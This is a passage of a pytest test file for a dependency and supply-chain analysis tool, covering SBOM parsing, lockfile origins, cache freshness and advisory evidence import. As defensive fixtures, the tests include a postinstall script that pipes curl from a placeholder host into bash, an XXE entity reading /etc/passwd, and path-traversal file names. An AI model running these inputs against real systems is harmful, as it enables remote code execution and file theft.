        (tmp_path / name).write_text(json.dumps(result.to_dict()))
    result = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "before.json", "after.json"
    )
    assert result["counts"]["declarations_removed"] == 1
    assert result["counts"]["declarations_added"] == 0


def test_external_inventory_cli_and_pagination_are_read_only(tmp_path, capsys):
    bom = {
        "bomFormat": "CycloneDX",
        "specVersion": "1.7",
        "components": [
            {
                "bom-ref": str(i),
                "name": f"package-{i}",
                "purl": f"pkg:npm/package-{i}@1.0.0",
            }
            for i in range(3)
        ],
    }
    (tmp_path / "bom.json").write_text(json.dumps(bom))
    assert main(["sbom", str(tmp_path), "bom.json", "--limit", "2"]) == 0
    page = json.loads(capsys.readouterr().out)
    assert len(page["components"]) == 2 and page["next_offset"] == 2
    assert main(["sbom", str(tmp_path), "bom.json", "--offset", "2"]) == 0
    assert len(json.loads(capsys.readouterr().out)["components"]) == 1
    assert not (tmp_path / ".depcheck").exists()


@pytest.mark.parametrize(
    "field,value",
    [
        ("type", []),
        ("scope", "dev"),
        ("licenses", {}),
        ("licenses", [{"expression": ""}]),
        ("licenses", [{"license": {"id": 42}}]),
        ("licenses", [{"license": {}}]),
        ("licenses", [{"license": {"id": "MIT"}, "expression": "MIT"}]),
    ],
)
def test_sbom_rejects_malformed_component_assertions_at_cli_boundary(
    tmp_path, capsys, field, value
):
    component = {"name": "library", "purl": "pkg:npm/library@1.0.0", field: value}
    path = tmp_path / "bom.json"
    original = json.dumps(
        {"bomFormat": "CycloneDX", "specVersion": "1.7", "components": [component]}
    ).encode()
    path.write_bytes(original)
    assert main(["sbom", str(tmp_path), "bom.json"]) == 2
    output = capsys.readouterr()
    assert not output.out and "SBOM" in output.err
    assert path.read_bytes() == original and not (tmp_path / ".depcheck").exists()


def test_dependency_origins_keep_versions_instances_and_multiple_roots(
    tmp_path, capsys
):
    (tmp_path / "package.json").write_text(
        '{"dependencies":{"one":"1.0.0","other":"1.0.0"}}'
    )
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"one": "1.0.0", "other": "1.0.0"}},
                    "node_modules/one": {
                        "version": "1.0.0",
                        "dependencies": {"shared": "1.0.0"},
                    },
                    "node_modules/other": {
                        "version": "1.0.0",
                        "dependencies": {"shared": "2.0.0"},
                    },
                    "node_modules/one/node_modules/shared": {
                        "version": "1.0.0",
                        "dependencies": {"one": "1.0.0"},
                    },
                    "node_modules/shared": {"version": "2.0.0"},
                },
            }
        )
    )
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    before = (tmp_path / ".depcheck/index.sqlite3").read_bytes()
    result = service.explain_dependency(
        "shared", ecosystem="npm", project_id="npm:npm:."
    )
    origins = result["origins"]
    assert {
        (
            tuple(n["package"] for n in p["nodes"]),
            p["nodes"][-1]["version"],
            p["nodes"][-1]["instance"],
        )
        for p in origins["paths"]
    } == {
        (("one", "shared"), "1.0.0", "node_modules/one/node_modules/shared"),
        (("other", "shared"), "2.0.0", "node_modules/shared"),
    }
    assert all(p["declarations"][0]["path"] == "package.json" for p in origins["paths"])
    assert not origins["truncated"] and origins["complete"]
    assert (
        main(
            [
                "explain",
                str(tmp_path),
                "shared",
                "--ecosystem",
                "npm",
                "--origin-limit",
                "1",
            ]
        )
        == 0
    )
    limited = json.loads(capsys.readouterr().out)["origins"]
    assert (
        len(limited["paths"]) == 1 and limited["truncated"] and not limited["complete"]
    )
    assert service.dependency_impact("shared", ecosystem="npm")["origins"] == origins
    assert (tmp_path / ".depcheck/index.sqlite3").read_bytes() == before


def test_dependency_origins_include_direct_targets_and_other_direct_ancestors(tmp_path):
    (tmp_path / "package.json").write_text(
        '{"dependencies":{"parent":"1.0.0","child":"2.0.0"}}'
    )
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"parent": "1.0.0", "child": "2.0.0"}},
                    "node_modules/parent": {
                        "version": "1.0.0",
                        "dependencies": {"child": "2.0.0"},
                    },
                    "node_modules/child": {"version": "2.0.0"},
                },
            }
        )
    )
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    origins = service.explain_dependency("child")["origins"]
    assert origins["complete"]
    assert {tuple(n["package"] for n in p["nodes"]) for p in origins["paths"]} == {
        ("child",),
        ("parent", "child"),
    }


def test_dependency_origins_preserve_missing_graph_and_depth_limits(tmp_path):
    (tmp_path / "requirements.txt").write_text("requests>=2\n")
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    origins = service.explain_dependency("requests", ecosystem="PyPI")["origins"]
    assert not origins["complete"] and not origins["paths"]
    assert origins["diagnostics"]
    with pytest.raises(ValueError):
        service.explain_dependency("requests", origin_depth=0)


@pytest.mark.parametrize("kind", ["oversized", "duplicate", "symlink"])
def test_external_json_rejects_unsafe_or_ambiguous_input(tmp_path, kind):
    path = tmp_path / "bom.json"
    if kind == "oversized":
        path.write_bytes(b" " * (8 * 1024 * 1024 + 1))
    elif kind == "duplicate":
        path.write_text('{"bomFormat":"CycloneDX","bomFormat":"other"}')
    else:
        target = tmp_path / "real.json"
        target.write_text('{"bomFormat":"CycloneDX","specVersion":"1.7"}')
        path.symlink_to(target)
    with pytest.raises((OSError, ValueError)):
        DependencyAgentService(tmp_path).inspect_dependency_sbom("bom.json")


def test_evidence_pages_bound_payload_and_keep_full_impact_counts(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies":{"lib":"1.0.0"}}')
    (tmp_path / "app.js").write_text('import "lib";\n' * 1200)
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    first = service.query_dependencies(limit=1)
    assert len(json.dumps(first).encode()) < 256 * 1024
    assert first["truncated"] and first["evidence_truncated"]
    entry = first["dependencies"][0]
    assert entry["evidence_page"]["counts"]["usages"] == 1200
    seen = []
    offset = 0
    while offset is not None:
        page = service.explain_dependency(
            "lib", evidence_limit=100, evidence_offset=offset
        )
        seen.extend(u["location"]["line"] for u in page["usages"])
        offset = page["evidence_page"]["next_offset"]
    assert seen == list(range(1, 1201))
    impact = service.dependency_impact("lib", evidence_limit=10)
    assert impact["usage_count"] == 1200
    assert impact["evidence_page"]["counts"]["usages"] == 1200
    assert len(impact["usages"]) == 10
    with pytest.raises(ValueError):
        service.query_dependencies(evidence_offset=-1)


def test_scan_and_explain_reuse_work_without_accepting_changed_evidence(
    tmp_path, monkeypatch
):
    from depcheck.diagnostics.profiling import capture_profile

    (tmp_path / "package.json").write_text('{"dependencies":{"lib":"1.0.0"}}')
    source = tmp_path / "app.js"
    source.write_text('import "lib";')
    original = RepositoryScanner.scan
    scans = []

    def measured(self, *args, **kwargs):
        scans.append(1)
        return original(self, *args, **kwargs)

    monkeypatch.setattr(RepositoryScanner, "scan", measured)
    service = DependencyAgentService(tmp_path)
    service.scan_repository()
    assert len(scans) == 1
    with capture_profile() as profile:
        service.explain_dependency("lib")
    assert profile["query.freshness"]["calls"] == 1
    assert profile["storage.work"]["snapshot_reads"] == 1
    cache = tmp_path / ".depcheck/index.sqlite3"
    before = cache.read_bytes()

    def changed(self, *args, **kwargs):
        result = original(self, *args, **kwargs)
        source.write_text('import "new";')
        return result

    monkeypatch.setattr(RepositoryScanner, "scan", changed)
    with pytest.raises(RuntimeError, match="changed during scanning"):
        service.scan_repository()
    assert cache.read_bytes() == before

    # Changing source after the first receipt check must not pair an old
    # analysis with the new source digest and publish it as a fresh cache.
    from depcheck.indexing import indexer

    source.write_text('import "lib";')
    monkeypatch.setattr(RepositoryScanner, "scan", measured)
    original_digests = indexer._bundle_file_digests

    def changed_during_fingerprinting(*args, **kwargs):
        source.write_text('import "new";')
        return original_digests(*args, **kwargs)

    monkeypatch.setattr(indexer, "_bundle_file_digests", changed_during_fingerprinting)
    with pytest.raises(RuntimeError, match="changed during scanning"):
        service.scan_repository()
    assert cache.read_bytes() == before


def test_tool_response_budget_handles_oversized_single_evidence(tmp_path, monkeypatch):
    from depcheck.agent.paging import bounded_response, evidence_page

    payload = {
        "schema": "depcheck.agent.dependency-explanation.v1",
        "package": "lib",
        "usages": [{"reference": "字" * 100000}],
        "imports": [],
    }
    bounded = evidence_page(payload, limit=20, offset=0)
    assert bounded["error"]["code"] == "response.budget-exceeded"
    assert len(json.dumps(bounded).encode()) < 256 * 1024
    assert bounded_response({"inventory": ["x" * 300000]})["tool_result_omitted"]
    assert len(payload["usages"]) == 1

    # Impact errors return early, without the successful evidence-page path.
    service = DependencyAgentService(tmp_path)
    error = {"error": {"code": "dependency.ambiguous", "choices": ["字" * 100000]}}
    monkeypatch.setattr(service, "_explain_dependency", lambda *args, **kwargs: error)
    impact = service.dependency_impact("lib")
    assert impact["error"]["code"] == "response.budget-exceeded"
    assert impact["tool_result_omitted"]
    assert len(json.dumps(impact, indent=2).encode()) < 256 * 1024
    error["error"]["choices"] = ["lib"]
    assert service.dependency_impact("lib") == error


@pytest.mark.parametrize(
    "schema",
    [
        "depcheck.index.v3",
        "depcheck.index.v4",
        "depcheck.index.v5",
        "depcheck.index.v6",
    ],
)
def test_legacy_query_is_read_only_and_refresh_rebuilds_source_evidence(
    tmp_path, schema
):
    import sqlite3

    from depcheck.indexing import RepositoryIndex, RepositoryIndexer
    from depcheck.indexing.store import IndexStore

    (tmp_path / "requirements.txt").write_text("requests==2.31.0\n")
    path = tmp_path / ".depcheck/index.sqlite3"
    path.parent.mkdir()
    with closing(sqlite3.connect(path)) as c, c:
        c.executescript(
            """
            CREATE TABLE metadata (
                key TEXT PRIMARY KEY,
                value TEXT NOT NULL
            );
            CREATE TABLE resolved_dependencies (
                project_id TEXT NOT NULL REFERENCES projects(project_id)
                    ON DELETE CASCADE,
                ecosystem TEXT NOT NULL,
                package TEXT NOT NULL,
                display_name TEXT NOT NULL,
                purl TEXT,
                version TEXT NOT NULL,
                source_path TEXT NOT NULL,
                line INTEGER,
                column_number INTEGER,
                direct INTEGER NOT NULL,
                integrity TEXT,
                instance_id TEXT,
                origin_json TEXT NOT NULL
            );
            """
        )
        c.execute("INSERT INTO metadata VALUES ('schema', ?)", (schema,))
        assert "metadata_json" not in {
            row[1] for row in c.execute("PRAGMA table_info(resolved_dependencies)")
        }
    before = path.read_bytes(), path.stat().st_mtime_ns
    with pytest.raises(RuntimeError, match="incompatible"):
        RepositoryIndex(tmp_path).dependencies()
    assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    RepositoryIndexer().refresh(tmp_path)
    with IndexStore(tmp_path, read_only=True) as store:
        assert store.metadata()["schema"] == "depcheck.index.v8"
        assert "metadata_json" in {
            row[1]
            for row in store.connection.execute(
                "PRAGMA table_info(resolved_dependencies)"
            )
        }
    assert (
        RepositoryIndex(tmp_path).dependencies()[0]["declarations"][0]["metadata"][
            "origin"
        ]["public"]
        is True
    )


@pytest.mark.parametrize("filtered", [False, True])
def test_bzlmod_index_keeps_scopes_requests_and_readonly_freshness(tmp_path, filtered):
    root_manifest = tmp_path / "MODULE.bazel"
    root_manifest.write_text(
        'bazel_dep(name="fmt",version="11.0.0",repo_name="format")\n'
    )
    child = tmp_path / "child"
    child.mkdir()
    (child / "MODULE.bazel").write_text(
        'bazel_dep(name="fmt",version="10.0.0",dev_dependency=True)\n'
    )
    lock = tmp_path / "MODULE.bazel.lock"
    lock.write_text('{"lockFileVersion":26,"moduleExtensions":{}}')
    service = DependencyAgentService(tmp_path)
    selection = {"ecosystems": ["Bazel"]} if filtered else {}
    service.index_repository(**selection)
    assert (
        service.explain_dependency("fmt", ecosystem="Bazel")["error"]["code"]
        == "dependency.ambiguous"
    )
    cache = tmp_path / ".depcheck/index.sqlite3"
    before = cache.read_bytes(), cache.stat().st_mtime_ns
    scan = RepositoryScanner().scan(
        tmp_path, RepositoryScanOptions(security=False, enabled_ecosystems=("Bazel",))
    )
    expected = {
        bundle.project.project_id: {
            capability.name: {
                "state": capability.state.value,
                "complete": capability.complete,
                "reason": capability.reason,
            }
            for capability in bundle.capabilities
        }
        for bundle in scan.bundles
    }
    context = service.repository_context()
    assert {p["project_id"]: p["capabilities"] for p in context["projects"]} == expected
    assert expected["bazel:bzlmod:."]["usage"]["state"] == "unsupported"
    record = service.explain_dependency(
        "fmt", ecosystem="Bazel", project_id="bazel:bzlmod:."
    )
    assert record["declarations"][0]["metadata"]["arguments"]["repo_name"] == "format"
    assert record["declarations"][0]["location"]["path"] == "MODULE.bazel"
    assert record["resolved_versions"] == [] and not record["evidence_complete"]
    assert (
        service.dependency_impact(
            "fmt", ecosystem="Bazel", project_id="bazel:bzlmod:child"
        )["usage_count"]
        == 0
    )
    assert cache.read_bytes() == before[0] and cache.stat().st_mtime_ns == before[1]
    old_stat = root_manifest.stat()
    root_manifest.write_text(root_manifest.read_text().replace("11.0.0", "12.0.0"))
    import os

    os.utime(root_manifest, ns=(old_stat.st_atime_ns, old_stat.st_mtime_ns))
    assert service.repository_context()["stale"]
    with pytest.raises(RuntimeError, match="stale"):
        service.explain_dependency(
            "fmt", ecosystem="Bazel", project_id="bazel:bzlmod:."
        )
    assert cache.read_bytes() == before[0] and cache.stat().st_mtime_ns == before[1]
    service.index_repository(**selection)
    assert not service.repository_context()["stale"]
    lock.write_text('{"lockFileVersion":27,"moduleExtensions":{}}')
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    root_manifest.unlink()
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    assert service.query_dependencies(ecosystem="Bazel")["count"] == 1


@pytest.mark.parametrize("mode", ["project", "script"])
@pytest.mark.parametrize("helper_name", ["deps.cmake", "deps.cmake.in"])
def test_cmake_index_retains_origins_and_detects_helper_changes(
    tmp_path, mode, helper_name
):
    from depcheck.indexing import RepositoryIndex

    if mode == "project":
        (tmp_path / "CMakeLists.txt").write_text("include(FetchContent)\n")
    project_id = "cmake:cmake:." if mode == "project" else "cmake:cmake-script:."
    helper = tmp_path / helper_name
    helper.write_text(
        "FetchContent_Declare(Catch2 GIT_REPOSITORY https://github.com/catchorg/Catch2.git GIT_TAG v3.8.1)\n"
    )
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    assert not service.repository_context()["complete"]
    assert not service.repository_context()["stale"]
    cache = tmp_path / ".depcheck/index.sqlite3"
    before = cache.read_bytes()
    record = service.explain_dependency(
        "CATCH2", ecosystem="CMake", project_id=project_id
    )
    assert record["resolved_versions"] == []
    assert record["purl"] is None
    assert record["declarations"][0]["location"]["path"] == helper_name
    assert record["declarations"][0]["metadata"]["options"]["GIT_TAG"] == ["v3.8.1"]
    assert (
        RepositoryIndex(tmp_path).dependencies(package="CATCH2", project_id=project_id)[
            0
        ]["package"]
        == "catch2"
    )
    assert cache.read_bytes() == before
    helper.write_text(helper.read_text().replace("v3.8.1", "main"))
    assert service.repository_context()["stale"]
    with pytest.raises(RuntimeError, match="stale"):
        service.query_dependencies(ecosystem="CMake")
    service.index_repository()
    assert service.query_dependencies(ecosystem="CMake")["dependencies"][0][
        "declarations"
    ][0]["metadata"]["options"]["GIT_TAG"] == ["main"]
    (tmp_path / ("extra." + helper_name)).write_text(
        "find_package(Other CONFIG REQUIRED)\n"
    )
    assert service.repository_context()["stale"]
    service.index_repository()
    assert service.query_dependencies(ecosystem="CMake")["count"] == 2
    if mode == "script":
        (tmp_path / "CMakeLists.txt").write_text("include(deps.cmake)\n")
        assert service.repository_context()["stale"]
        service.index_repository()
        assert (
            service.query_dependencies(ecosystem="CMake", project_id=project_id)[
                "count"
            ]
            == 0
        )
        assert (
            service.query_dependencies(ecosystem="CMake", project_id="cmake:cmake:.")[
                "count"
            ]
            == 2
        )


def test_external_security_reports_keep_source_assertions_and_read_only_cache(tmp_path):
    import base64
    import hashlib

    make_python_project(tmp_path)
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    cache = tmp_path / ".depcheck/index.sqlite3"
    original = cache.read_bytes(), cache.stat().st_mtime_ns
    evidence = tmp_path / ".tmp"
    evidence.mkdir()
    cve = {
        "dataType": "CVE_RECORD",
        "dataVersion": "5.1.1",
        "cveMetadata": {
            "cveId": "CVE-2026-12345",
            "state": "REJECTED",
            "dateUpdated": "2026-10-18T00:00:00Z",
        },
        "containers": {
            "cna": {
                "providerMetadata": {"orgId": "original"},
                "rejectedReasons": [{"lang": "en", "value": "duplicate"}],
            },
            "adp": [
                {
                    "providerMetadata": {"orgId": "other"},
                    "problemTypes": [
                        {
                            "descriptions": [
                                {
                                    "cweId": "CWE-79",
                                    "description": "reported weakness",
                                    "lang": "en",
                                }
                            ]
                        }
                    ],
                }
            ],
        },
    }
    (evidence / "cve.json").write_text(json.dumps(cve))
    projected = service.inspect_evidence(".tmp/cve.json", "cve", limit=1)
    assert projected["total"] == 2 and projected["next_offset"] == 1
    assert projected["metadata"]["state"] == "REJECTED"
    adp = service.inspect_evidence(".tmp/cve.json", "cve", limit=1, offset=1)
    assert adp["records"][0]["weaknesses"][0]["cweId"] == "CWE-79"
    assert adp["records"][0]["provider"]["orgId"] == "other"
    assert adp["finding_effect"] == "none"
    statement = {
        "_type": "https://in-toto.io/Statement/v1",
        "subject": [
            {
                "name": "../../MUST_NOT_READ",
                "digest": {"sha256": hashlib.sha256(b"selected").hexdigest()},
            }
        ],
        "predicateType": "https://example.test/predicate/v1",
        "predicate": {"command": "touch MUST_NOT_RUN"},
    }
    (evidence / "artifact").write_bytes(b"selected")
    (evidence / "proof.json").write_text(
        json.dumps(
            {
                "payloadType": "application/vnd.in-toto+json",
                "payload": base64.b64encode(json.dumps(statement).encode()).decode(),
                "signatures": [
                    {
                        "keyid": "../../PRIVATE_KEY",
                        "sig": base64.b64encode(b"unverified").decode(),
                    }
                ],
            }
        )
    )
    proof = service.inspect_evidence(
        ".tmp/proof.json", "attestation", artifact_file=".tmp/artifact"
    )
    assert proof["records"][0]["digest_match"] is True
    assert not proof["records"][0]["identity_verified"]
    assert proof["metadata"]["verification_status"] == "not-performed"
    assert not (tmp_path / "MUST_NOT_RUN").exists()
    assert original == (cache.read_bytes(), cache.stat().st_mtime_ns)


def test_vex_preserves_unknown_and_does_not_suppress_even_not_affected(tmp_path):
    service = DependencyAgentService(tmp_path)
    vex = {
        "@context": "https://openvex.dev/ns/v0.2.0",
        "@id": "urn:example:vex",
        "author": "issuer",
        "timestamp": "2026-10-18T00:00:00Z",
        "version": 1,
        "statements": [
            {
                "vulnerability": {"name": "CVE-2026-12345"},
                "products": [{"@id": "pkg:pypi/demo@1"}],
                "status": "under_investigation",
            },
            {
                "vulnerability": {"name": "CVE-2026-12345"},
                "products": [{"@id": "pkg:pypi/demo@1"}],
                "status": "not_affected",
                "justification": "vulnerable_code_not_in_execute_path",
            },
        ],
    }
    path = tmp_path / "vex.json"
    path.write_text(json.dumps(vex))
    result = service.inspect_evidence("vex.json", "vex")
    assert [row["status"] for row in result["records"]] == [
        "under_investigation",
        "not_affected",
    ]
    assert all(row["suppresses_findings"] is False for row in result["records"])
    del vex["statements"][1]["justification"]
    path.write_text(json.dumps(vex))
    with pytest.raises(ValueError, match="impact statement"):
        service.inspect_evidence("vex.json", "vex")


def test_cwe_catalog_projection_is_versioned_bounded_and_rejects_entities(tmp_path):
    service = DependencyAgentService(tmp_path)
    path = tmp_path / "cwe.xml"
    path.write_text(
        '<Weakness_Catalog xmlns="http://cwe.mitre.org/cwe-7" Name="sample" Version="4.20" Date="2026-10-18"><Weaknesses><Weakness ID="79" Name="XSS" Abstraction="Base" Status="Stable"><Description>Reported classification</Description><Related_Weaknesses><Related_Weakness Nature="ChildOf" CWE_ID="74" View_ID="1000"/></Related_Weaknesses></Weakness></Weaknesses></Weakness_Catalog>'
    )
    result = service.inspect_evidence("cwe.xml", "cwe")
    assert result["metadata"]["version"] == "4.20"
    assert result["metadata"]["schema_version"] == "7.x"
    assert result["records"][0]["relationships"][0]["CWE_ID"] == "74"
    assert result["finding_effect"] == "none"
    path.write_text(path.read_text().replace('Version="4.20"', 'Version="4.21"'))
    assert service.inspect_evidence("cwe.xml", "cwe")["metadata"]["version"] == "4.21"
    # This fixture follows MITRE's published Schema 8 namespace and element names;
    # it checks the supported projection, not full XSD conformance.
    path.write_text(
        '<Weakness_Catalog xmlns="http://cwe.mitre.org/cwe-8" Name="sample" '
        'Version="5.0" Date="2026-10-28"><Weaknesses><Weakness ID="1475" '
        'Name="Incomplete Data/State Propagation" Abstraction="Base" '
        'Status="Stable"><Description>Reported classification</Description>'
        "<Technical_Nuance>Not part of the current projection</Technical_Nuance>"
        "<Dimensions><Dimension>Behavior</Dimension></Dimensions>"
        '<Related_Weaknesses><Related_Weakness Nature="Overlaps" CWE_ID="1464">'
        "<Dimensions><Dimension>Behavior</Dimension></Dimensions><Note>Not projected"
        "</Note></Related_Weakness></Related_Weaknesses></Weakness></Weaknesses>"
        '<Groupings><Grouping ID="1459" Name="Example"/></Groupings>'
        "</Weakness_Catalog>"
    )
    result = service.inspect_evidence("cwe.xml", "cwe")
    assert result["metadata"]["version"] == "5.0"
    assert result["metadata"]["schema_version"] == "8.0"
    assert "groupings" in result["metadata"]["omitted_sections"]
    assert "technical-nuance" in result["metadata"]["omitted_sections"]
    assert "relationship-dimensions-and-notes" in result["metadata"]["omitted_sections"]
    assert result["records"][0]["relationships"][0]["Nature"] == "Overlaps"
    assert result["finding_effect"] == "none"
    for namespace, version in (("cwe-7", "5.0"), ("cwe-8", "4.21")):
        path.write_text(
            f'<Weakness_Catalog xmlns="http://cwe.mitre.org/{namespace}" '
            f'Name="sample" Version="{version}" Date="2026-10-28">'
            "<Weaknesses/></Weakness_Catalog>"
        )
        with pytest.raises(ValueError, match="Only CWE"):
            service.inspect_evidence("cwe.xml", "cwe")
    path.write_text(
        '<!DOCTYPE x [<!ENTITY secret SYSTEM "file:///etc/passwd">]><x>&secret;</x>'
    )
    with pytest.raises(ValueError, match="DTD/entity"):
        service.inspect_evidence("cwe.xml", "cwe")


def test_cwe_catalog_accepts_full_catalog_scale_with_bounded_output(tmp_path):
    path = tmp_path / "cwe.xml"
    header = (
        b'<Weakness_Catalog xmlns="http://cwe.mitre.org/cwe-8" Version="5.0">'
        b'<Weaknesses><Weakness ID="79"/></Weaknesses><Groupings>'
    )
    footer = b"</Groupings></Weakness_Catalog>"
    grouping = b"<Grouping>" + b"x" * 85 + b"</Grouping>"
    path.write_bytes(header + grouping * 100_001 + footer)
    result = DependencyAgentService(tmp_path).inspect_evidence("cwe.xml", "cwe")
    assert result["metadata"]["version"] == "5.0"
    assert result["metadata"]["schema_version"] == "8.0"
    assert result["total"] == 1
    assert [record["id"] for record in result["records"]] == ["CWE-79"]


def test_govulncheck_import_uses_findings_modes_and_granularity(tmp_path):
    messages = [
        {
            "config": {
                "protocol_version": "v1.0.0",
                "scanner_name": "govulncheck",
                "scanner_version": "v1.1.4",
                "scan_mode": "source",
                "scan_level": "symbol",
                "go_version": "go1.25",
            }
        },
        {"osv": {"id": "GO-2026-0001"}},
        {
            "finding": {
                "osv": "GO-2026-0001",
                "trace": [{"module": "example.com/lib", "version": "v1.0.0"}],
            }
        },
        {
            "finding": {
                "osv": "GO-2026-0001",
                "trace": [
                    {
                        "module": "example.com/lib",
                        "version": "v1.0.0",
                        "package": "example.com/lib/api",
                        "function": "Unsafe",
                    },
                    {
                        "module": "example.com/app",
                        "package": "main",
                        "function": "main",
                    },
                ],
            }
        },
    ]
    path = tmp_path / "govuln.json"
    path.write_text("\n".join(json.dumps(value, indent=2) for value in messages))
    service = DependencyAgentService(tmp_path)
    result = service.inspect_evidence("govuln.json", "govulncheck")
    assert [row["granularity"] for row in result["tables"]["findings"]] == [
        "module",
        "symbol",
    ]
    assert (
        result["tables"]["findings"][1]["trace_order"] == "vulnerable-symbol-to-entry"
    )
    assert result["metadata"]["completion_status"].startswith("unknown")
    messages[0]["config"]["scan_level"] = "package"
    path.write_text("\n".join(json.dumps(value) for value in messages))
    with pytest.raises(ValueError, match="scan level"):
        service.inspect_evidence("govuln.json", "govulncheck")


def test_python_callable_propagation_resolves_callbacks_returns_and_shadowing(tmp_path):
    (tmp_path / "lib.py").write_text(
        "def vulnerable():\n    pass\ndef factory():\n    return vulnerable\ndef invoke(callback):\n    callback()\n"
    )
    (tmp_path / "app.py").write_text(
        "from lib import factory as make, invoke, vulnerable as hidden\ndef main():\n    chosen = make()\n    invoke(chosen)\ndef shadow(hidden):\n    hidden()\n"
    )
    spec = {
        "schema": "depcheck.python-call-analysis.v1",
        "sources": [
            {"path": "app.py", "module": "app"},
            {"path": "lib.py", "module": "lib", "package_purl": "pkg:pypi/demo@1"},
        ],
        "entries": ["app:main"],
        "vulnerability_symbols": [
            {"advisory_id": "CVE-2026-12345", "node_id": "lib:vulnerable"}
        ],
    }
    (tmp_path / "analysis.json").write_text(json.dumps(spec))
    result = DependencyAgentService(tmp_path).analyze_python_calls(
        "analysis.json", limit=100
    )
    assessment = result["tables"]["assessments"][0]
    assert assessment["path"] == ["app:main", "lib:invoke", "lib:vulnerable"]
    assert not assessment["not_affected_established"]
    assert not any(
        edge["source"] == "app:shadow" and edge["target"] == "lib:vulnerable"
        for edge in result["tables"]["edges"]
    )
    assert any(
        call["scope"] == "app:shadow" for call in result["tables"]["unresolved_calls"]
    )
    assert result["metadata"]["coverage"]["state"] == "incomplete"
    assert set(result["metadata"]["source_hashes"]) == {"app.py", "lib.py"}
    spec["sources"][0]["path"] = "../escape.py"
    (tmp_path / "analysis.json").write_text(json.dumps(spec))
    with pytest.raises((ValueError, OSError)):
        DependencyAgentService(tmp_path).analyze_python_calls("analysis.json")


def test_offline_osv_reevaluation_matches_versions_aliases_and_preserves_input(
    tmp_path,
    monkeypatch,
):
    (tmp_path / "requirements.txt").write_text("demo==1.5\n")
    scan = (
        RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
        .to_dict()
    )
    (tmp_path / "snapshot.json").write_text(json.dumps(scan))
    database = {
        "schema": "depcheck.osv-database.v1",
        "generated_at": "2026-10-18T00:00:00Z",
        "records": [
            {
                "schema_version": "1.7.0",
                "id": identifier,
                "modified": "2026-10-18T00:00:00Z",
                "aliases": ["CVE-2026-12345"],
                "affected": [
                    {
                        "package": {"name": "demo", "ecosystem": "PyPI"},
                        "ranges": [
                            {
                                "type": "ECOSYSTEM",
                                "events": [{"introduced": "0"}, {"fixed": "2"}],
                            }
                        ],
                    }
                ],
            }
            for identifier in ("OSV-ONE", "OSV-TWO")
        ],
    }
    (tmp_path / "osv.json").write_text(json.dumps(database))
    before = (tmp_path / "snapshot.json").read_bytes()
    service = DependencyAgentService(tmp_path)

    def reject_session(*args, **kwargs):
        pytest.fail("offline advisory interpretation constructed an HTTP session")

    monkeypatch.setattr("requests.Session", reject_session)
    result = service.reevaluate_vulnerabilities("snapshot.json", "osv.json")
    row = result["observations"][0]
    assert row["status"] == "matched" and row["matching_complete"]
    assert len(row["vulnerabilities"]) == 1
    assert row["vulnerabilities"][0]["advisory_ids"] == ["OSV-ONE", "OSV-TWO"]
    assert row["vulnerabilities"][0]["fix_version"] == "2"
    assert result["global_vulnerability_coverage"] == "unknown"
    assert before == (tmp_path / "snapshot.json").read_bytes()
    for record in database["records"]:
        record["withdrawn"] = "2026-10-17T00:00:00Z"
    (tmp_path / "osv.json").write_text(json.dumps(database))
    retired = service.reevaluate_vulnerabilities("snapshot.json", "osv.json")
    assert retired["observations"][0]["status"] == "not-matched-in-supplied-records"


def test_package_supply_signals_provenance_and_registry_opt_in(tmp_path, monkeypatch):
    service = DependencyAgentService(tmp_path)
    (tmp_path / "old.json").write_text(json.dumps({"name": "demo", "scripts": {}}))
    (tmp_path / "new.json").write_text(
        json.dumps(
            {
                "name": "demo",
                "scripts": {"postinstall": "curl https://example.test/data | bash"},
            }
        )
    )
    result = service.compare_package_behavior("old.json", "new.json")
    script = result["changes"][0]["after"]
    assert script["lifecycle"] and set(script["capabilities"]) == {
        "network-transfer",
        "shell-execution",
    }
    assert script["executed"] is False and script["maliciousness"] == "not-established"
    names = service.compare_package_names(
        "requsets", ["requests", "something-else"], "PyPI"
    )
    assert names["signals"][0]["mechanism"] == "adjacent-transposition"
    monkeypatch.setattr(
        "requests.Session.get",
        lambda *args, **kwargs: pytest.fail("network without opt-in"),
    )
    with pytest.raises(ValueError, match="allow_network"):
        service.verify_registry_package("PyPI", "requests")
    scan = (
        RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
        .to_dict()
    )
    (tmp_path / "scan.json").write_text(json.dumps(scan))
    exported = service.export_evidence(
        "scan.json", "provenance", input_files=("new.json",)
    )
    assert exported["predicate"]["signature_status"] == "unsigned"
    assert exported["predicate"]["inputs"][0]["name"] == "new.json"
    policy = service.export_evidence("scan.json", "policy")
    assert (
        policy["evaluation_status"] == "not-evaluated"
        and not policy["external_evaluator_invoked"]
    )


@pytest.mark.parametrize(
    "status,identity,expected",
    [
        (200, "requests", "reported-present"),
        (404, None, "not-found-at-queried-source"),
        (503, None, "unknown"),
        (200, "other", "unknown"),
    ],
)
def test_explicit_registry_lookup_pins_destination_and_distinguishes_outcomes(
    tmp_path, monkeypatch, status, identity, expected
):
    from depcheck.security.supply_chain import verify_registry_package

    calls = []

    class Response:
        status_code = status

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def iter_content(self, chunk_size):
            yield json.dumps({"info": {"name": identity, "version": "2.0b1"}}).encode()

    class Session:
        trust_env = True

        def get(self, url, **kwargs):
            assert self.trust_env is False
            calls.append((url, kwargs))
            return Response()

        def close(self):
            pass

    monkeypatch.setattr("requests.Session", Session)
    result = verify_registry_package(
        "PyPI", "Requests", version="2.0b1", allow_network=True
    )
    assert (
        result["existence"] == expected and result["source_trust"] == "not-established"
    )
    assert calls[0][0] == "https://pypi.org/pypi/requests/2.0b1/json"
